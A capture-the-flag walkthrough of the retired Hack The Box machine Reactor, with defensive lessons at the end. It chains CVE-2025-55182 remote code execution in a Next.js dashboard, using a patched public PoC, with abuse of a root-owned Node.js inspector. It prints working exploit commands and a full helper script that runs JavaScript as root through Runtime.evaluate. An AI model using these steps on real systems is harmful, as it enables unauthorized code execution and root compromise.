---
title: "Hack The Box — Reactor"
summary: "Exploit React2Shell in a Next.js dashboard, then use a localhost Node.js inspector running as root to read both flags directly from the initial foothold."
platform: "Hack The Box"
contentType: "machine"
publicationPolicy: "retired"
difficulty: "Easy"
os: "Linux"
solvedAt: 2027-01-01
publishedAt: 2027-01-01
tags:
  - enumeration
  - react2shell
  - nextjs
  - remote-code-execution
  - nodejs-inspector
  - privilege-escalation
tools:
  - Nmap
  - curl
  - Python 3
  - Node.js
  - Chrome DevTools Protocol
cves:
  - CVE-2025-55182
htbUrl: "https://app.hackthebox.com/machines/900"
cover: "/images/writeups/hackthebox/machines/reactor/cover.png"
coverAlt: "Reactor machine artwork showing nuclear cooling towers inside a green circular frame"
featured: false
draft: false
---

> This write-up documents an authorized, retired Hack The Box machine. Retirement was verified on 1 January 2027 using an [official HTB achievement page](https://labs.hackthebox.com/achievement/machine/1786086/900), which explicitly displayed **RETIRED** as the machine state. Flag values, debugger session identifiers and personal VPN details are omitted. Use your own running instance.

## Executive summary

Reactor exposes ReactorWatch, a nuclear-monitoring dashboard served by a vulnerable Next.js application. React2Shell provides unauthenticated command execution as the `node` service account. Process enumeration then reveals a separate monitoring worker running as `root` with the Node.js inspector enabled on `127.0.0.1:9229`. The initial service account can reach that listener. Connecting to its WebSocket endpoint and issuing a `Runtime.evaluate` request executes JavaScript inside the root process, allowing both flag files to be read.

This walkthrough follows the route actually validated during the solve: **web RCE → node → root inspector → both flags**. The supplied machine synopsis already identified React2Shell and the privileged debugger, so this was an AI-assisted validation of a known attack path, not a blind discovery. The debugger was reachable from the initial foothold; an SSH session as `engineer` was unnecessary. The final result confirmed root execution and file access, rather than an interactive root shell.

## Target information

| Item | Value |
| --- | --- |
| Target | `Reactor` |
| Platform | Hack The Box |
| Difficulty | Easy |
| Operating system | Linux |
| Web application | ReactorWatch |
| Public TCP services | SSH `22`, HTTP `3000` |
| Confirmed Next.js version | `15.0.3`, from the server process title |
| Confirmed Node.js version | `20.20.2`, from `node --version` |
| Initial account | `node`, UID `999` |
| Privileged service | `/opt/uptime-monitor/worker.js`, running as `root` |
| Internal debugger | `127.0.0.1:9229` |

All command blocks below run in **Kali** unless explicitly described otherwise. The `-c` argument to `exploit.py` is executed on **Reactor**. Consequently, a request to `127.0.0.1` inside that argument addresses Reactor, not Kali. Keep using the same terminal so the environment variables and virtual environment remain available.

## Enumeration

### Prepare the working directory

Connect Kali to the HTB Machines VPN and spawn your own instance. Replace `TARGET_IP` before running these commands:

```bash
mkdir -p ~/Documents/HackTheBox/Reactor/evidence
cd ~/Documents/HackTheBox/Reactor
export TARGET_IP='TARGET_IP'
export TARGET_URL="http://${TARGET_IP}:3000"
```

### Scan the target

The original scan used all TCP ports, service detection and default scripts:

```bash
nmap "$TARGET_IP" -T5 -sCV -p- | tee evidence/nmap.txt
```

Relevant output:

```text
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.16
3000/tcp open  ppp?
```

The `ppp?` label is an uncertain service guess. The response on port `3000` contains HTTP headers and an HTML document. It is the web application, not evidence of a PPP service.

The scan also reported a retransmission-cap warning. `-T5` was the setting used during this solve, but it can miss responses on a lossy VPN. If your results differ, repeat the relevant port checks with less aggressive timing before assuming a service is absent.

### Inspect ReactorWatch

Open the value of `$TARGET_URL` in the browser. The page shows the ReactorWatch dashboard with core status, temperature, pressure and coolant-flow panels. Its displayed application version, `v3.2.1`, is not the React or Next.js version.

Save the HTTP response and list the JavaScript assets:

```bash
curl -sS --max-time 15 \
  -D evidence/headers.txt \
  "$TARGET_URL/" \
  -o evidence/index.html

cat evidence/headers.txt
grep -oE 'src="[^"]+\.js[^"]*"' evidence/index.html
```

The important headers were:

```http
HTTP/1.1 200 OK
Vary: RSC, Next-Router-State-Tree, Next-Router-Prefetch, Next-Router-Segment-Prefetch, Accept-Encoding
x-nextjs-cache: HIT
x-nextjs-prerender: 1
X-Powered-By: Next.js
Content-Type: text/html; charset=utf-8
```

### Findings

- The externally exposed web application is Next.js, with React Server Components-related response headers.
- Those headers identify the technology but do not establish an exact package version or prove exploitability.
- The supplied synopsis pointed to React2Shell. A successful command-execution test, followed by local process enumeration, would provide stronger evidence than the banner alone.

## Initial access

### Select and prepare the proof of concept

[CVE-2025-55182](https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components) concerns unsafe handling of attacker-controlled React Server Components payloads and can allow unauthenticated remote code execution. The [Next.js advisory](https://nextjs.org/blog/CVE-2025-66478) explains the downstream impact on affected applications using the App Router.

The solve used [Chocapikk's public Python PoC](https://github.com/Chocapikk/CVE-2025-55182). Pinning the revision keeps its options and the small correction below reproducible:

```bash
git clone https://github.com/Chocapikk/CVE-2025-55182.git
cd CVE-2025-55182
git checkout e28b89c5be0854863fb01bae70bfafb22fe93d2b

python3 -m venv .venv
source .venv/bin/activate
python -m pip install requests urllib3 rich rich-click fake-useragent
```

That revision randomizes the reference index in its multipart payload while retaining a fixed `$Q2` chunks reference. During the solve, requests were inconsistent until the reference index was fixed to `1`. Apply the same change before continuing:

```bash
python - <<'PY'
from pathlib import Path

p = Path("exploit.py")
src = p.read_text()
old = "random_ref_idx = str(random.randint(1, 9))"
new = 'random_ref_idx = "1"'

if old not in src:
    raise SystemExit("Expected line not found; inspect your PoC revision before editing.")

backup = Path("exploit.py.bak")
if not backup.exists():
    backup.write_text(src)

p.write_text(src.replace(old, new, 1))
print("Fixed reference index; original saved as exploit.py.bak")
PY
```

This is a local PoC correction. It does not modify the target application. A second quoting limitation is addressed below by keeping simple commands free of embedded double quotes and encoding the longer JavaScript program for transport.

### Confirm command execution

```bash
python exploit.py -u "$TARGET_URL" --timeout 30 -c 'id'
```

Observed result:

```text
Success
uid=999(node) gid=988(node) groups=988(node)
```

Then identify the host and working directory:

```bash
python exploit.py -u "$TARGET_URL" --timeout 30 \
  -c 'whoami; hostname; pwd'
```

```text
Success
node
reactor
/opt/reactor-app
```

This establishes remote command execution as `node`. The PoC returns command output through a redirect-related response header; it is not an interactive shell. Each invocation starts a separate command, so directory changes made in one request do not persist into the next.

## Privilege escalation

### Identify the root worker and its listener

Enumerate processes and listening TCP sockets through the existing foothold:

```bash
python exploit.py -u "$TARGET_URL" --timeout 30 \
  -c 'ps aux 2>&1 || true'

python exploit.py -u "$TARGET_URL" --timeout 30 \
  -c 'ss -lntp 2>&1 || true'
```

Relevant process entries, with unrelated columns omitted:

```text
USER  PID   COMMAND
node  1402  next-server (v15.0.3)
root  1408  /usr/bin/node --inspect=127.0.0.1:9229 /opt/uptime-monitor/worker.js
```

Relevant listening sockets:

```text
LISTEN  127.0.0.1:9229
LISTEN  0.0.0.0:22
LISTEN  *:3000
```

The process title confirms Next.js `15.0.3`. More importantly, the separate monitoring process is owned by root and has debugging enabled. The Node.js inspector can evaluate JavaScript in the inspected process. Its loopback address limits remote network access, but does not inherently restrict access to the process owner.

This creates a potential privilege boundary failure: a low-privileged local process may be able to control a high-privileged runtime. We still need to demonstrate that `node` can reach the listener and use it.

### Discover the WebSocket endpoint

```bash
python exploit.py -u "$TARGET_URL" --timeout 15 \
  -c 'curl --noproxy 127.0.0.1 -sS --connect-timeout 3 --max-time 5 http://127.0.0.1:9229/json/list 2>&1 || true'
```

The response included the following fields; the per-process identifier is redacted:

```json
[
  {
    "description": "node.js instance",
    "title": "/opt/uptime-monitor/worker.js",
    "type": "node",
    "url": "file:///opt/uptime-monitor/worker.js",
    "webSocketDebuggerUrl": "ws://127.0.0.1:9229/<SESSION_UUID>"
  }
]
```

The request originated from `node` on Reactor and succeeded. This is the evidence that the local debugger is reachable from the foothold. A tunnel from Kali is not required for this route because the WebSocket client can also run on Reactor.

Do not reuse the redacted URL or a session identifier from an earlier instance. The program below obtains the current endpoint automatically.

### Check the available Node.js client

```bash
python exploit.py -u "$TARGET_URL" --timeout 15 \
  -c 'node --version; node -p globalThis.WebSocket 2>&1 || true'
```

```text
Success
v20.20.2
undefined
```

`undefined` does not mean WebSocket support must be installed. In this Node.js release, the built-in client is enabled by the `--experimental-websocket` command-line flag. The root-side expression also uses `process.getBuiltinModule`, which is available in this version. These choices avoid adding packages to the target.

### Evaluate inside the root process and retrieve both flags

The following helper is run locally from the PoC directory. It invokes the existing exploit with a Base64-encoded JavaScript program. On Reactor, a short-lived Node.js client connects to the inspector and asks it to evaluate a narrow expression: verify UID `0`, then read `/home/engineer/user.txt` and `/root/root.txt`.

Create the helper in Kali:

```bash
cat > read_flags.py <<'PY'
import base64
import os
import subprocess
import sys

js = r"""
const timer = setTimeout(() => finish({error: "Inspector timeout"}), 8000);

function finish(value) {
  clearTimeout(timer);
  console.log(JSON.stringify(value, null, 2));
  setTimeout(() => process.exit(0), 100);
}

async function main() {
  const response = await fetch("http://127.0.0.1:9229/json/list");
  const targets = await response.json();
  const target = targets.find(t => t.webSocketDebuggerUrl);
  if (!target) throw new Error("No debugger target");

  const ws = new WebSocket(target.webSocketDebuggerUrl);

  ws.addEventListener("open", () => {
    const expression = `(() => {
      const uid = process.getuid();
      if (uid !== 0) return {uid, error: "Target is not root"};

      const fs = process.getBuiltinModule("fs");
      const result = {uid, flags: {}};

      for (const path of ["/home/engineer/user.txt", "/root/root.txt"]) {
        try {
          result.flags[path] = fs.readFileSync(path, "utf8").trim();
        } catch (e) {
          result.flags[path] = e.message;
        }
      }
      return result;
    })()`;

    ws.send(JSON.stringify({
      id: 1,
      method: "Runtime.evaluate",
      params: {expression, returnByValue: true}
    }));
  });

  ws.addEventListener("message", event => {
    const message = JSON.parse(event.data);
    if (message.id !== 1) return;
    finish(message.result?.result?.value ?? message);
    ws.close();
  });

  ws.addEventListener("error", () => finish({error: "WebSocket error"}));
}

main().catch(e => finish({error: e.message}));
"""

encoded = base64.b64encode(js.encode()).decode()
command = (
    f"printf %s {encoded} | base64 -d | "
    "node --experimental-websocket --input-type=module 2>&1 || true"
)

subprocess.run([
    sys.executable, "exploit.py",
    "-u", os.environ["TARGET_URL"],
    "--timeout", "20",
    "-c", command
], check=True)
PY

python read_flags.py
```

The successful response from the solve, with both flag values removed:

```text
Success
{
  "uid": 0,
  "flags": {
    "/home/engineer/user.txt": "[REDACTED_USER_FLAG]",
    "/root/root.txt": "[REDACTED_ROOT_FLAG]"
  }
}
```

Submit the actual values returned by your own instance in HTB's user and root flag fields. The placeholders above are not answers.

### Why the escalation works

There are two Node.js contexts involved. The temporary client launched through the web RCE still runs as `node`. The expression passed to `Runtime.evaluate`, however, runs inside the existing **root-owned worker**. That is why its `process.getuid()` returns `0` and its filesystem reads can access root's flag.

`returnByValue: true` sends the resulting object back as JSON. The client prints it, and the original web exploit returns that output to Kali. The client process exits after collecting the response; the expression does not terminate the monitoring worker. No target files are created by this helper, and it does not install a persistent shell.

Base64 is used only to transport the JavaScript through the PoC's fragile quoting layer. It is not encryption and is not the privilege-escalation mechanism. The security failure is the reachable debugger attached to a root process.

## What did not work

### Inconsistent requests with the original PoC

After initial success, one combined enumeration request timed out and another process-listing request returned `Failed (status: 500)`. The timeout's exact cause was not established. We did not treat either response as evidence that the target was patched or unavailable.

Inspection of the PoC identified randomized reference indices alongside a fixed chunks reference. Fixing the index to `1` and retrying a minimal `id` request restored successful enumeration. Keep that correction when following the pinned revision above.

### Commands containing embedded double quotes

Both a quoted curl option and a quoted `node -p` expression returned HTTP `500`. The PoC builds JSON by string concatenation and does not correctly escape embedded double quotes in this path. Equivalent commands without those internal quotes succeeded.

This distinction matters: the double quotes around `"$TARGET_URL"` are processed locally by Kali's shell. Double quotes inside the text passed to `-c` are sent into the exploit's payload builder. The final helper avoids this failure by passing an encoded program through a quote-free remote command.

### A missing global WebSocket

The initial `node -p globalThis.WebSocket` check returned `undefined`. Enabling Node 20's built-in client with `--experimental-websocket` resolved that specific compatibility issue. It was not a network-access failure.

### Interpreting errors while reproducing the route

If an unexpected error appears, first retry the minimal `id` command. If that times out, check ordinary HTTP availability from Kali:

```bash
curl -sS -o /dev/null -w 'HTTP %{http_code}\n' \
  --max-time 10 "$TARGET_URL/"
```

During this solve, the ordinary page still returned HTTP `200`. That check only establishes HTTP availability; it does not prove that the exploit or debugger works.

Once `id` succeeds, retry `/json/list` separately. A curl error printed after the PoC's `Success` label means the remote command ran but the local debugger request failed. Likewise, the final helper must return UID `0` **and actual file contents**, not just `Success`, before considering the flag retrieval complete. If it reports a missing file, inspect the path on your own instance rather than treating an error message as a flag.

## Attack path

1. Enumerate TCP services and identify the Next.js dashboard on port `3000`.
2. Validate React2Shell using a minimal `id` command, obtaining execution as `node`.
3. Enumerate processes and discover the root-owned monitoring worker started with `--inspect`.
4. Confirm the foothold can reach `127.0.0.1:9229/json/list` and obtain its current WebSocket endpoint.
5. Launch a local WebSocket client on Reactor and send `Runtime.evaluate` to the root process.
6. Confirm UID `0` and read both flag files through that privileged execution context.

## Lessons learned

- **Loopback binding is not user isolation.** A service listening only on localhost can still be reachable by another local account, including one obtained through a web compromise.
- **Debuggers inherit the impact of the process they inspect.** A root-owned Node.js inspector can provide root-level JavaScript execution. Disable it outside controlled debugging sessions, and run monitoring workers with the least privileges they need.
- **Validate one layer at a time.** HTTP availability, successful web RCE, debugger discovery and privileged evaluation are separate observations. Distinguishing them made the `500` responses easier to diagnose.
- **Read public PoCs before relying on them.** Payload randomization and string escaping affected this tool's reliability. Pinning the revision and documenting the correction makes the procedure repeatable.
- **Patch the exposed application as well as removing the debugger.** Use currently supported, patched React/Next.js releases following the vendor advisories. Fixing the privileged service alone leaves the initial web RCE exposed.
- **Detection should connect web and host activity.** Investigate unexpected shell or Node.js child processes from the web service account, unusual Server Function requests, and connections from service accounts to debug listeners. Restrict local access where a debugger is temporarily required.

## References

- [Official HTB Reactor machine page](https://www.hackthebox.com/machines/reactor)
- [Official HTB achievement page showing Reactor as retired](https://labs.hackthebox.com/achievement/machine/1786086/900)
- [React: Critical Security Vulnerability in React Server Components](https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components)
- [Next.js security advisory for the React Server Components vulnerability](https://nextjs.org/blog/CVE-2025-66478)
- [Chocapikk React2Shell PoC at the revision used in this walkthrough](https://github.com/Chocapikk/CVE-2025-55182/tree/e28b89c5be0854863fb01bae70bfafb22fe93d2b)
- [Node.js debugging guide and inspector security implications](https://nodejs.org/learn/getting-started/debugging)
- [Node.js 20: experimental WebSocket command-line option](https://nodejs.org/download/release/latest-v20.x/docs/api/cli.html#--experimental-websocket)
- [Node.js 20: process.getBuiltinModule](https://nodejs.org/docs/latest-v20.x/api/process.html#processgetbuiltinmoduleid)
- [Chrome DevTools Protocol: Runtime.evaluate](https://chromedevtools.github.io/devtools-protocol/v8/Runtime/#method-evaluate)
